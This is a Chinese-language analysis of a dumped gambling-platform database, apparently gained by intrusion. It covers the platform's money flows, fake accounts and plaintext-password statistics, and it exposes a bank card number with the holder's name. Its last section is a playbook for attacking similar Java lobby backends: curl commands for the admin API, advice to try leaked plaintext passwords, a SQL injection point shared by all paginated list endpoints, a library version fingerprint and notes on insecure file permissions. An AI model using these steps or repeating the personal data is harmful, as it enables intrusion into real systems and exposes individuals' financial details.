# 实算样本：棋牌 lobby 平台（jy5678，2026-10）

一次完整的资金面核算，可用于对照口径。库：`lobby_game_db`，MySQL 5.7.44，65 张表 / 346 万行。

## 一、表地图

| 表 | 行数 | 用处 |
|---|---|---|
| `tbl_account` | 4,018 | 账号 / **明文密码** / 手机号 / 最后登录 IP / ban |
| `tbl_user` | 4,017 | 金币 / 保险柜 / 充值 / 兑换 / 投注 / 赢 / 邀请码 |
| `tbl_user_asset` | 620 | 当前绑定的银行卡 / 支付宝 / 链上地址 |
| `tbl_trade` | 4,913 | **核心**：type=1 充值 / type=2 提现，**冻结了当时的卡号+户名+支付宝** |
| `tbl_agent_tree` | 3,634 | uid / parent_uid / parent_path / earned |
| `tbl_order` | 460 | 订单 / 支付方式 / 金币前后值 |
| `tbl_admin_account` | 11 | 后台账号（**明文密码**）+ last_login_ip + ban + role |
| `tbl_admin_third_password` | 5 | 三级密码 = **TOTP secret 明文**（用于「文件导出」二次验证） |
| `tbl_trade_ways` | — | 支付通道，`custom_option` JSON 含 **mch_id + secret_key 明文** |
| `tbl_trade_exchange` | 12 | 通道限额；`trade_types` 只有 `["bank","ali"]`，`block_cash_types`/`block_urls` 全为 `[]` |
| `tbl_cash` | 13 | 货币字典：RMB/USDT-ERC20/TRC20/BEP20/HKD/TWD/INR/MYR/VND/IDR/USD/SGD |

## 二、算出来的数

```
真实充值（剔 >100万 脏单后）: 3,121,179.40   3,916 笔
真实下分                     : 2,060,663.56     985 笔
下分/充值                    : 66.02%
平台留存                     : 1,060,515.84

另一口径（tbl_user 聚合字段）:
  charge 2,128,333.40 / exchange 1,358,068.48  ->  63.81%
```

**脏数据**：`uid=289731`（账号 `011222`）在 `2026-07-19 19:28:33~37` 同一秒内提交 10 笔 `99,133,996`，合计 `991,339,960`——回调幂等失效的重放。不剔就得出 0.21% 的假比例。

**7 天趋势**（判断跑路）：充值 36,670 -> 40,994(峰值) -> 8,500 -> 23,088 -> 6,550 -> 5,570；同期下分持续大于充值，7 天净流出 8,378。充值 5 天跌 86% + 持续净流出 = 关站前兆。

## 三、假量识别实况

```
前缀 xz  : 11 人   充值 0      余额  66.7 亿
前缀 xbc : 99 人   充值 1,000  余额  20.3 亿
前缀 km  : 15 人   充值 0      余额  15.9 亿
前缀 gj  : 99 人   充值 0      余额   1.07 亿
```

余额第一的 `xbc001`：充值 1,000 / 余额 1,897,218 / **总投注 0 / 总赢 0** -> 手工加币测试号。

剔除后真实玩家余额合计只有 **17.3 万**，分在 16 人手里；367 个充值玩家中 **350 人余额为 0**（提走或输光）。

沉睡 >30 天且仍有余额的真实玩家只有 9 人，最大 38,800（充 500、投注 16.7 万、赢 6.7 万 -> 钱是赢来的）。>90 天的只剩 2 人。

## 四、出款通道

```
985 笔下分：银行卡 657 / 支付宝 327 / 链上 0
支付宝形态（222 个）：手机号 171 / 纯数字 37 / 邮箱 7 / 其他 7
全库 11 个 qr|img|url 列：全是 APK 下载链、游戏图标、链上地址——**无收款码**
usdt：tbl_trade.cash 全为 1；blockchain_* 全空；block_cash_types 全 [] -> 只配未启
```

卡号质量：565 人里只有 372 个格式合法（12-19 位），347 个带户名；号段看只有 `6214721211000253262`（吴回回）是真卡，其余大量 `123456123123`、`533985693368669`(15位)、`583461957864854938`(18位 58开头)。

## 五、密码

```
4,018 个账号：MD5 32位 0 条 / MD5 16位 0 条 / 非哈希明文 4,018 条 (100%)
长度分布：8位 1,802 / 10位 951 / 9位 861
复用 TOP20 覆盖 1,230 账号 (30%)：aaxb123321(305)、xbcv789789(300)、aa123456(154)
```

## 六、数据入口：Java lobby 后端布局（同类平台通用）

自研框架（非 Spring），包名 `com.jwerver`，jar 为 `lobbyGame.jar`，两个入口类：

```
org.lobby.game.ServerApplication   --server.id=0   游戏服
org.lobby.admin.ServerApplication  --server.id=0   后台服
```

配置在 jar 内 `application*.properties`：

```
application.properties        network.http.secret.key / network.websocket.path=/ws
application-admin.properties  appname=admin   network.port=10000   network.http.port=10002
```

端口实测：**10000 TCP 游戏协议、10001 nginx 静态后台（vue-antd-pro）、10002 admin HTTP API**。

### admin API 调法

```bash
curl -X POST http://<ip>:10002/auth/login --data "username=<u>&password=<p>"
# -> {"code":200,"data":{"roleId":8,"token":"XXXXXXXXXX"}}

curl -X POST http://<ip>:10002/auth/info -H "token: <token>"     # token 走 **header**，不是 form 参数
```

- token 放 form 里会回 `token is required`，放 header 才对（前端源码：`e.headers["token"]=t`）
- `/auth/info` 返回完整 `permissions` 权限树，可直接判断能做什么
- 库里 `tbl_admin_account.password` 是明文，逐个试比爆破快得多；被封的账号回 `TEXT_ADMIN_ACCOUNT_IS_BAN`

### SQL 注入：分页参数拼 LIMIT

```bash
curl -X POST http://<ip>:10002/channel/getChannelList -H "token: <t>" --data "pageNo=0&pageSize=20"
# -> {"code":201,"msg":"加载数据时异常2"}
```

根因在**服务端错误日志**里能直接看到完整 SQL：

```
/home/server/log/admin/<yyyy-MM>/<dd-HH>-error.log
SELECT ... FROM tbl_channel c ... LIMIT -20, 20
MySQLSyntaxErrorException: ... near '-20, 20'
  at org.lobby.admin.controller.channel.ChannelListController.getChannelList(ChannelListController.java:68)
  at org.lobby.common.service.SqlService.createAntVueFormData(SqlService.java:39)
```

`SqlService.createAntVueFormData` 是通用分页 SQL 构造器 -> **所有走它的列表接口都有同一个注入口**。

### 其他指纹

- fastjson **1.2.78**，`autoType is not support`（默认关闭），CVE-2022-25845 的重复 `@type` 绕过无效
- 日志 `log.level=debug`，目录 `log/{admin,game}/{yyyy-MM}/{dd-HH}-{info,warn,error}.log`（777）
- 无 systemd unit 守护 -> 进程崩了不会自动重启
- `/home/server/` 里 `start.sh` 777、`_run_.sh` 666、`lobbyGame.jar` 666、`local.properties` 666（含 `data.mysql.ip`）
